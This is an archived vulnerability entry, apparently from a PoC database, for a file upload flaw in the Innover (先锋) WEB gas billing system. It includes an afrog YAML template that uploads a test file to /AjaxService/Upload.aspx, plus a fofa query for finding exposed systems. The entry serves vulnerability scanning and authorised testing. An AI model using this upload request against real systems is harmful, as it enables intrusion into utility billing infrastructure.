---
title: 'innover-ibs-ajaxservice-fileupload: 先锋 WEB 燃气收费系统文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 先锋WEB燃气收费系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/innover-ibs-ajaxservice-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/q8NGokUjHBb8Scy9Zyf532cVOG3FdkuQPF95Q7PvybgqZ4De2wAuEqaBMhbOFEoedl_UrEMKzpcFuRs30u7iAVSP6hMGgbwsJIubgf144P3D8IhIrP1jk3_ZLv-md2uZYSf0__dON0-lZe43OeU
references:
- https://github.com/xingchennb/POC-/blob/main/%E5%85%88%E9%94%8BWEB%E7%87%83%E6%B0%94%E6%94%B6%E8%B4%B9%E7%B3%BB%E7%BB%9F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.vpss.cc/402.html
- https://www.ddpoc.com/DVB-2024-5933.html
- https://cn-sec.com/archives/2401763.html
- https://github.com/admin772/POC
---

# innover-ibs-ajaxservice-fileupload: 先锋 WEB 燃气收费系统文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/q8NGokUjHBb8Scy9Zyf532cVOG3FdkuQPF95Q7PvybgqZ4De2wAuEqaBMhbOFEoedl_UrEMKzpcFuRs30u7iAVSP6hMGgbwsJIubgf144P3D8IhIrP1jk3_ZLv-md2uZYSf0__dON0-lZe43OeU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：先锋WEB燃气收费系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

智慧燃气业务云平台，简称iBS（Innover Business System），是先锋电子创新研发的智慧燃气营收业务管理云平台。它全面、灵活的满足了客户关系管理和核心业务需求。系统支持客户档案的统一管理，普表、IC卡表、物联网表的多类型表具管理，支持市场主流IC卡表、物联网表的接入运营。系统涵盖用户管理、抄表管理、收费管理、财务报表、监控分析、多种渠道服务等各业务应用，实现了各种业务功能、各个服务场景之间的有机协同。fofa: app="先锋WEB燃气收费系统"

## PoC

```yaml
id: innover-ibs-ajaxservice-fileupload

info:
  name: 先锋 WEB 燃气收费系统文件上传漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    智慧燃气业务云平台，简称iBS（Innover Business System），是先锋电子创新研发的智慧燃气营收业务管理云平台。它全面、灵活的满足了客户关系管理和核心业务需求。系统支持客户档案的统一管理，普表、IC卡表、物联网表的多类型表具管理，支持市场主流IC卡表、物联网表的接入运营。系统涵盖用户管理、抄表管理、收费管理、财务报表、监控分析、多种渠道服务等各业务应用，实现了各种业务功能、各个服务场景之间的有机协同。
    fofa: app="先锋WEB燃气收费系统"
  reference:
    - http://www.innover.com.cn/
    - https://mp.weixin.qq.com/s?__biz=MzIyNzU2NDIwOA==&mid=2247488683&idx=2&sn=6cb6d6c1c12b345b7672b92eedce5203
  tags: innover,ibs,fileupload
  created: 2024/01/16

set:
  rboundary: randomLowercase(8)
  filename: randomLowercase(6)
  folder: year(0) + month(0)
rules:
  r0:
    request:
      method: POST
      path: /AjaxService/Upload.aspx
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"Fdata\"; filename=\"{{filename}}.txt\"\r\n\
        Content-Type: image/jpeg\r\n\
        \r\n\
        test\r\n\
        \r\n\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"submit\"\r\n\
        \r\n\
        submin\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: |
      response.status == 200 &&
      response.body.bcontains(bytes('\\UploadFile\\'+folder+'\\')) && 
      response.body.bcontains(b'.txt')
expression: r0()
```

独立文件：[`pocs/2025/2025_innover-ibs-ajaxservice-fileupload-先锋-web-燃气收费系统文件上传漏洞.yaml`](../../pocs/2025/2025_innover-ibs-ajaxservice-fileupload-先锋-web-燃气收费系统文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/innover-ibs-ajaxservice-fileupload.yaml
- https://github.com/xingchennb/POC-/blob/main/%E5%85%88%E9%94%8BWEB%E7%87%83%E6%B0%94%E6%94%B6%E8%B4%B9%E7%B3%BB%E7%BB%9F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.vpss.cc/402.html
- https://www.ddpoc.com/DVB-2024-5933.html
- https://cn-sec.com/archives/2401763.html
- https://github.com/admin772/POC
